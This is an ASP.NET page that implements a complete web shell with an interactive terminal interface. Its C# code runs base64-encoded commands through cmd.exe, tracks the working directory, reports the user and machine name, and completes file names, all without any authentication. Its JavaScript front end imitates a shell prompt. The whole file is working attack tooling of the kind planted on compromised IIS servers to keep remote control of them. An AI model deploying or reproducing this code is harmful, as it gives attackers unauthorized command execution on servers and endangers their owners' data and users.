<%@ Page Language="C#" Debug="false" ValidateRequest="false" EnableViewState="false" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Collections.Generic" %>
<%@ Import Namespace="System.Text.RegularExpressions" %>
<%@ Import Namespace="System.Web" %>
<script runat="server">
static string B64E(string s){ if(s==null)s=""; return Convert.ToBase64String(Encoding.UTF8.GetBytes(s)); }
static string B64D(string s){ if(string.IsNullOrEmpty(s))return ""; try{return Encoding.UTF8.GetString(Convert.FromBase64String(s));}catch{return "";} }
static string JEsc(string s){ if(s==null)return ""; StringBuilder sb=new StringBuilder(s.Length+16);
    foreach(char c in s){ switch(c){ case '"': sb.Append("\\\""); break; case '\\': sb.Append("\\\\"); break;
        case '\n': sb.Append("\\n"); break; case '\r': sb.Append("\\r"); break; case '\t': sb.Append("\\t"); break;
        case '/': sb.Append("\\/"); break;
        default: if(c<' '||c==(char)0x2028||c==(char)0x2029) sb.AppendFormat("\\u{0:x4}",(int)c); else sb.Append(c); break; } }
    return sb.ToString(); }
static string SafeCwd(string cwd){
    if(!string.IsNullOrEmpty(cwd)){ try{ if(Directory.Exists(cwd)) return cwd; }catch{} }
    try{ string h=Environment.GetFolderPath(Environment.SpecialFolder.UserProfile); if(!string.IsNullOrEmpty(h)&&Directory.Exists(h)) return h; }catch{}
    try{ return Directory.GetCurrentDirectory(); }catch{}
    return "C:\\";
}
static string ExecCmd(string cmd, string cwd){
    StringBuilder o=new StringBuilder();
    try{
        ProcessStartInfo psi=new ProcessStartInfo();
        psi.FileName="cmd.exe";
        psi.Arguments="/d /c "+cmd;
        psi.RedirectStandardOutput=true;
        psi.RedirectStandardError=true;
        psi.UseShellExecute=false;
        psi.CreateNoWindow=true;
        psi.StandardOutputEncoding=Encoding.UTF8;
        psi.StandardErrorEncoding=Encoding.UTF8;
        try{ if(Directory.Exists(cwd)) psi.WorkingDirectory=cwd; }catch{}
        using(Process p=Process.Start(psi)){
            string so=p.StandardOutput.ReadToEnd();
            string se=p.StandardError.ReadToEnd();
            if(!p.WaitForExit(60000)){ try{p.Kill();}catch{} o.Append("[command timed out after 60s]\r\n"); }
            o.Append(so); o.Append(se);
        }
    }catch(Exception ex){ o.Append("[exec error] "+ex.Message); }
    return o.ToString();
}
static string DoCd(string arg, ref string cwd){
    if(arg==null) arg="";
    arg=arg.Trim();
    if(arg.Length>=2 && arg[0]=='"' && arg[arg.Length-1]=='"') arg=arg.Substring(1,arg.Length-2);
    if(arg.Length==0){ try{ cwd=Environment.GetFolderPath(Environment.SpecialFolder.UserProfile); }catch{} return ""; }
    if(arg=="~"){ try{ cwd=Environment.GetFolderPath(Environment.SpecialFolder.UserProfile); }catch{} return ""; }
    if(arg.StartsWith("~/")||arg.StartsWith("~\\")) arg=Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile), arg.Substring(2));
    try{
        string resolved;
        if(Path.IsPathRooted(arg)){
            if(arg.Length==2 && arg[1]==':') arg=arg+"\\";
            resolved=Path.GetFullPath(arg);
        } else {
            resolved=Path.GetFullPath(Path.Combine(cwd, arg));
        }
        if(Directory.Exists(resolved)){ cwd=resolved; return ""; }
        return "The system cannot find the path specified.\r\n";
    }catch(Exception ex){ return ex.Message+"\r\n"; }
}
static string FeatureShell(string cmd, string cwd){
    cwd=SafeCwd(cwd);
    string output="";
    if(cmd==null) cmd="";
    Match m=Regex.Match(cmd, @"^\s*cd(?:\s+(.*?))?\s*$", RegexOptions.IgnoreCase);
    if(m.Success){
        string arg=m.Groups[1].Success?m.Groups[1].Value:"";
        output=DoCd(arg, ref cwd);
    } else if(cmd.Trim().Length>0){
        output=ExecCmd(cmd, cwd);
    }
    return "{\"stdout\":\""+B64E(output)+"\",\"cwd\":\""+B64E(cwd)+"\"}";
}
static string FeaturePwd(){
    string cwd, user, host;
    try{ cwd=Environment.GetFolderPath(Environment.SpecialFolder.UserProfile); }catch{ cwd="C:\\"; }
    if(string.IsNullOrEmpty(cwd)||!Directory.Exists(cwd)){ try{cwd=Directory.GetCurrentDirectory();}catch{cwd="C:\\";} }
    try{ user=Environment.UserName; }catch{ user="?"; }
    try{ host=Environment.MachineName; }catch{ host="?"; }
    return "{\"cwd\":\""+B64E(cwd)+"\",\"user\":\""+B64E(user)+"\",\"host\":\""+B64E(host)+"\"}";
}
static string FeatureHint(string fileName, string cwd, string type){
    List<string> files=new List<string>();
    cwd=SafeCwd(cwd);
    if(fileName==null) fileName="";
    try{
        if(type=="cmd"){
            string pe=Environment.GetEnvironmentVariable("PATH"); if(pe==null) pe="";
            HashSet<string> seen=new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            foreach(string dir in pe.Split(';')){
                if(string.IsNullOrEmpty(dir)) continue;
                try{ if(!Directory.Exists(dir)) continue; }catch{ continue; }
                foreach(string ext in new[]{"*.exe","*.bat","*.cmd"}){
                    try{
                        foreach(string f in Directory.GetFiles(dir, fileName+ext)){
                            string name=Path.GetFileNameWithoutExtension(f);
                            if(seen.Add(name)) files.Add(name);
                        }
                    }catch{}
                }
            }
        } else {
            string dirPart=cwd, namePart=fileName;
            if(fileName.IndexOf('\\')>=0 || fileName.IndexOf('/')>=0){
                string full=Path.IsPathRooted(fileName)?fileName:Path.Combine(cwd, fileName);
                try{ dirPart=Path.GetDirectoryName(full)??cwd; namePart=Path.GetFileName(full); }catch{}
            }
            try{
                if(Directory.Exists(dirPart)){
                    foreach(string entry in Directory.GetFileSystemEntries(dirPart, namePart+"*")){
                        bool isDir=false; try{isDir=Directory.Exists(entry);}catch{}
                        files.Add(Path.GetFileName(entry)+(isDir?"\\":""));
                    }
                }
            }catch{}
        }
    }catch{}
    StringBuilder sb=new StringBuilder("{\"files\":[");
    for(int i=0;i<files.Count;i++){ if(i>0) sb.Append(","); sb.Append("\""+B64E(files[i])+"\""); }
    sb.Append("]}");
    return sb.ToString();
}
void Page_Load(object sender, EventArgs e){
    string feature=Request.QueryString["feature"];
    if(string.IsNullOrEmpty(feature)) feature=Request.Form["feature"];
    if(string.IsNullOrEmpty(feature)) return;
    Response.ContentType="application/json";
    Response.Cache.SetCacheability(HttpCacheability.NoCache);
    Response.AddHeader("X-Content-Type-Options","nosniff");
    string result="{}";
    try{
        if(feature=="shell"){
            string cmd=B64D(Request.Form["cmd"]);
            string cwd=B64D(Request.Form["cwd"]);
            result=FeatureShell(cmd, cwd);
        } else if(feature=="pwd"){
            result=FeaturePwd();
        } else if(feature=="hint"){
            string fn=B64D(Request.Form["filename"]);
            string cwd=B64D(Request.Form["cwd"]);
            string type=Request.Form["type"]; if(type==null) type="file";
            result=FeatureHint(fn, cwd, type);
        }
    }catch(Exception ex){ result="{\"error\":\""+JEsc(ex.Message)+"\"}"; }
    Response.Write(result);
    Response.End();
}
</script>
<!DOCTYPE html>
<html>
<head>
<title>shell</title>
<meta charset="UTF-8">
<style>
html,body{margin:0;padding:0;background:#000;color:#20c20e;font-family:Consolas,Menlo,monospace;height:100%;}
#shell{font-size:11pt;padding:6px;min-height:100%;box-sizing:border-box;}
#out{white-space:pre-wrap;margin:0;word-break:break-all;}
#row{display:flex;align-items:center;}
#cwd{padding-right:6px;white-space:nowrap;}
#cmd{background:transparent;color:#20c20e;border:none;outline:none;font-family:inherit;font-size:inherit;flex:1;caret-color:#20c20e;}
.p{color:#20c20e;}
</style>
</head>
<body>
<div id="shell">
<pre id="out">interactive shell ready.
</pre>
<div id="row">
<span id="cwd" class="p">loading...</span>
<span class="p">$&nbsp;</span>
<input id="cmd" autofocus autocomplete="off" spellcheck="false" />
</div>
</div>
<script>
var CWD='',USER='',HOST='';
var hist=[],hp=0;
function req(d,cb){
  var fd=new FormData();
  for(var k in d) fd.append(k,d[k]);
  var x=new XMLHttpRequest();
  x.open("POST", location.pathname+"?feature="+d.feature);
  x.onload=function(){ try{cb(JSON.parse(x.responseText));}catch(e){cb({error:"parse:"+e.message+":"+x.responseText.substring(0,200)});} };
  x.onerror=function(){ cb({error:"network"}); };
  x.send(fd);
}
function b64e(s){return btoa(unescape(encodeURIComponent(s)));}
function b64d(s){try{return decodeURIComponent(escape(atob(s)));}catch(e){return "";}}
function esc(s){return s.replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');}
function out(s){var el=document.getElementById("out"); el.innerHTML+=s; window.scrollTo(0,document.body.scrollHeight);}
function prompt(){document.getElementById("cwd").innerText=USER+"@"+HOST+":"+CWD;}
function run(c){
  out(esc(USER+"@"+HOST+":"+CWD+" $ "+c+"\n"));
  req({feature:"shell",cmd:b64e(c),cwd:b64e(CWD)},function(r){
    if(r.error){ out("ERROR: "+esc(r.error)+"\n"); return; }
    if(r.stdout){ var s=b64d(r.stdout); if(s) out(esc(s)); }
    if(r.cwd){ CWD=b64d(r.cwd); prompt(); }
  });
}
document.getElementById("cmd").addEventListener("keydown",function(e){
  if(e.key==="Enter"){
    var c=this.value; this.value="";
    if(c.length>0){ hist.push(c); hp=hist.length; run(c); }
    e.preventDefault();
  } else if(e.key==="ArrowUp"){
    if(hp>0){ hp--; this.value=hist[hp]; }
    e.preventDefault();
  } else if(e.key==="ArrowDown"){
    if(hp<hist.length-1){ hp++; this.value=hist[hp]; }
    else { hp=hist.length; this.value=""; }
    e.preventDefault();
  } else if(e.key==="Tab"){
    e.preventDefault();
    var v=this.value, parts=v.split(' '), last=parts[parts.length-1], type=parts.length<=1?"cmd":"file";
    var me=this;
    req({feature:"hint",filename:b64e(last),cwd:b64e(CWD),type:type},function(r){
      if(r.files && r.files.length===1){
        parts[parts.length-1]=b64d(r.files[0]); me.value=parts.join(' ');
      } else if(r.files && r.files.length>1){
        var names=[]; for(var i=0;i<r.files.length;i++) names.push(b64d(r.files[i]));
        out(names.join('  ')+"\n");
      }
    });
  }
});
document.getElementById("cmd").focus();
req({feature:"pwd"},function(r){
  if(r.cwd) CWD=b64d(r.cwd);
  if(r.user) USER=b64d(r.user);
  if(r.host) HOST=b64d(r.host);
  prompt();
});
</script>
</body>
</html>
